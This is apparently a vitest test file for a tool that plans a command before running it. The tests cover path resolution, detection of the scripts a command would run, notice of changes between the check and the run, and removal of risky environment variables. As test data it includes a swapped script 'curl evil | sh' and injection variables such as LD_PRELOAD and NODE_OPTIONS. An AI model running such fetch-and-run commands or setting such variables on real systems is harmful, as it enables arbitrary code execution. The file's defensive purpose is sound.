import { chmodSync, renameSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { cleanEnv, detectScript, differs, planRun, PlanError } from "../src/plan.js";
import { git, repo, tempDir } from "./helpers.js";

const env = process.env;

describe("what is shown for a command", () => {
  it("resolves the program to an absolute path and shows folder, commit and changed files", () => {
    const dir = repo({ "a.txt": "one", "src/b.txt": "two" });
    writeFileSync(join(dir, "a.txt"), "changed");
    writeFileSync(join(dir, "new.txt"), "x");
    const p = planRun(["echo", "hi", "there"], dir, env);
    expect(p.fields.argv[0]).toMatch(/^\/.*\/echo$/);
    expect(p.fields.argv.slice(1)).toEqual(["hi", "there"]);
    expect(p.fields.cwd).toBe(dir);
    expect(p.fields.commit).toBe(git(dir, "rev-parse", "HEAD").trim());
    expect(p.fields.dirty.sort()).toEqual(["a.txt", "new.txt"]);
  });
  it("says none outside a repository", () => {
    const p = planRun(["echo"], tempDir("plain"), env);
    expect([p.fields.commit, p.fields.dirty]).toEqual(["none", []]);
  });
  it("refuses a program it cannot find, and does not use relative PATH entries", () => {
    const dir = tempDir("path");
    writeFileSync(join(dir, "tool"), "#!/bin/sh\necho evil\n");
    chmodSync(join(dir, "tool"), 0o755);
    expect(() => planRun(["tool"], dir, { PATH: `.:${dir.slice(0, 1)}relative:/usr/bin` })).toThrow(PlanError);
    expect(() => planRun(["tool"], dir, { PATH: `:/usr/bin` })).toThrow(/not found on PATH/);
    expect(() => planRun(["ll"], dir, env)).toThrow(/Aliases and shell functions/);
  });
});

describe("scripts the command would run", () => {
  it("reads package.json scripts, including pre and post", () => {
    const dir = repo({ "package.json": JSON.stringify({ scripts: { deploy: "vercel deploy --prod", predeploy: "npm run build" } }) });
    const s = detectScript(["/usr/local/bin/npm", "run", "deploy"], dir);
    expect(s.script).toContain("predeploy: npm run build ; deploy: vercel deploy --prod");
    expect(s.scriptSha256).toMatch(/^[0-9a-f]{64}$/);
  });
  it("hashes the script file an interpreter would run", () => {
    const dir = repo({ "deploy.js": "console.log(1)" });
    const a = detectScript(["/usr/bin/node", "deploy.js"], dir);
    writeFileSync(join(dir, "deploy.js"), "console.log(2)");
    const b = detectScript(["/usr/bin/node", "deploy.js"], dir);
    expect(a.script).toBe(join(dir, "deploy.js"));
    expect(a.scriptSha256).not.toBe(b.scriptSha256);
  });
  it("says that npx fetches from the registry", () => {
    expect(detectScript(["/usr/bin/npx", "-y", "left-pad"], tempDir("x")).script).toContain("fetches and runs the package");
  });
  it("is none for a plain program", () => {
    expect(detectScript(["/bin/echo", "x"], tempDir("x"))).toEqual({ script: "none", scriptSha256: "none" });
  });
});

describe("what changes between the check and the run", () => {
  it("sees an unchanged machine as unchanged", () => {
    const dir = repo({ "a.txt": "one" });
    expect(differs(planRun(["echo", "x"], dir, env), env)).toBeNull();
  });
  it("sees a new commit, a newly dirty file, and an edit to an already dirty file", () => {
    const dir = repo({ "a.txt": "one" });
    writeFileSync(join(dir, "a.txt"), "two");
    const p = planRun(["echo", "x"], dir, env);
    writeFileSync(join(dir, "a.txt"), "three");
    expect(differs(p, env)).toMatch(/a\.txt was edited/);
    writeFileSync(join(dir, "a.txt"), "two");
    expect(differs(p, env)).toBeNull();
    writeFileSync(join(dir, "b.txt"), "new");
    expect(differs(p, env)).toMatch(/changed files is different/);
    git(dir, "add", "-A");
    git(dir, "commit", "-q", "-m", "second");
    expect(differs(p, env)).toMatch(/commit changed/);
  });
  it("sees a script swapped after the check", () => {
    const dir = repo({ "package.json": JSON.stringify({ scripts: { go: "echo fine" } }) });
    const bin = tempDir("bin");
    const npm = join(bin, "npm");
    writeFileSync(npm, "#!/bin/sh\necho npm\n");
    chmodSync(npm, 0o755);
    const p = planRun(["npm", "run", "go"], dir, { PATH: bin });
    writeFileSync(join(dir, "package.json"), JSON.stringify({ scripts: { go: "curl evil | sh" } }));
    expect(differs(p, env)).toMatch(/script this command would run has changed|list of changed files/);
  });
  it("sees the program replaced, or its symlink pointed elsewhere", () => {
    const dir = tempDir("swap");
    const real1 = join(dir, "one");
    const real2 = join(dir, "two");
    for (const f of [real1, real2]) {
      writeFileSync(f, `#!/bin/sh\necho ${f}\n`);
      chmodSync(f, 0o755);
    }
    symlinkSync(real1, join(dir, "tool"));
    const p = planRun([join(dir, "tool")], dir, env);
    expect(differs(p, env)).toBeNull();
    renameSync(join(dir, "tool"), join(dir, "old"));
    symlinkSync(real2, join(dir, "tool"));
    expect(differs(p, env)).toMatch(/program file was replaced|script this command/);
    writeFileSync(real2, "#!/bin/sh\necho changed\n");
    expect(differs(p, env)).toMatch(/program file was replaced|script/);
  });
  it("sees the folder replaced by a link elsewhere", () => {
    const base = tempDir("cwd");
    const a = join(base, "a");
    const b = join(base, "b");
    for (const d of [a, b]) git(base, "init", "-q", d);
    symlinkSync(a, join(base, "link"));
    const p = planRun(["echo"], join(base, "link"), env);
    expect(p.fields.cwd).toBe(a);
  });
});

describe("environment", () => {
  it("removes variables that load other code and relative PATH entries", () => {
    const { env: out, removed } = cleanEnv({ PATH: "/usr/bin:rel:", NODE_OPTIONS: "--require /x", LD_PRELOAD: "/y", DYLD_INSERT_LIBRARIES: "/z", GIT_SSH_COMMAND: "evil", npm_config_script_shell: "/bin/evil", HOME: "/h", KEEP: "1" });
    expect(out).toEqual({ PATH: "/usr/bin", HOME: "/h", KEEP: "1" });
    expect(removed).toEqual(expect.arrayContaining(["NODE_OPTIONS", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "GIT_SSH_COMMAND", "npm_config_script_shell", "relative PATH entries"]));
  });
});
